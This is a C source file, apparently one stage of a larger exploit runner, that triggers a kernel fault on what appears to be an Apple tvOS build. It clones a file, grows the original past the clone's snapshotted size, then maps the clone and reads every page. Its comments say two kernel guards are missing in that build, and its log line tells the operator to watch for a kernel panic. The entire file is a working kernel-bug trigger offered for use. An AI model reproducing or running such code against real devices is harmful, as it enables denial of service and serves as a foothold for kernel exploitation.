/* trigger_vmo.c - vmo-snapshot stale-size fault trigger
 * Confirmed-live: "Attempted fault on a copy of a file beyond snapshotted
 * file size" / "Invalid vmo_snapshot_policy" guards are ABSENT in 24K5286g.
 */
#include "runner.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <sys/clonefile.h>

#define SRC "/tmp/vl/cofsrc"
#define DST "/tmp/vl/cofdst"
#define MP  "/tmp/vl/cofmap"

int trigger_vmo_snapshot(int mode) {
    (void)mode;
    tvos_logf("[vmo] stage start: clonefile + stale-size fault");
    mkdir("/tmp", 0777);
    mkdir("/tmp/vl", 0777);
    unlink(SRC); unlink(DST); unlink(MP);

    int fd = open(SRC, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) { tvos_logf("[vmo] open src: %s", strerror(errno)); return -1; }
    pwrite(fd, "AAAA", 4, 0);
    ftruncate(fd, 0x10000);          /* size captured by the clone snapshot */
    fsync(fd);
    close(fd);

    if (clonefile(SRC, DST, 0) != 0) {
        tvos_logf("[vmo] clonefile: %s", strerror(errno));
        return -1;
    }

    fd = open(SRC, O_RDWR);
    ftruncate(fd, 0x2000000);        /* grow past the snapshotted size */
    pwrite(fd, "BBBB", 4, 0x800000);
    close(fd);

    int c = open(DST, O_RDONLY);
    if (c < 0) { tvos_logf("[vmo] open dst: %s", strerror(errno)); return -1; }
    char *m = mmap(NULL, 0x2000000, PROT_READ, MAP_PRIVATE, c, 0);
    if (m == MAP_FAILED) { tvos_logf("[vmo] mmap: %s", strerror(errno)); return -1; }
    volatile char sink = 0;
    for (off_t o = 0; o < 0x2000000; o += 0x1000) sink += m[o];
    tvos_logf("[vmo] faulted all pages (sink=%d) - watch for kernel panic", (int)sink);
    return -1;
}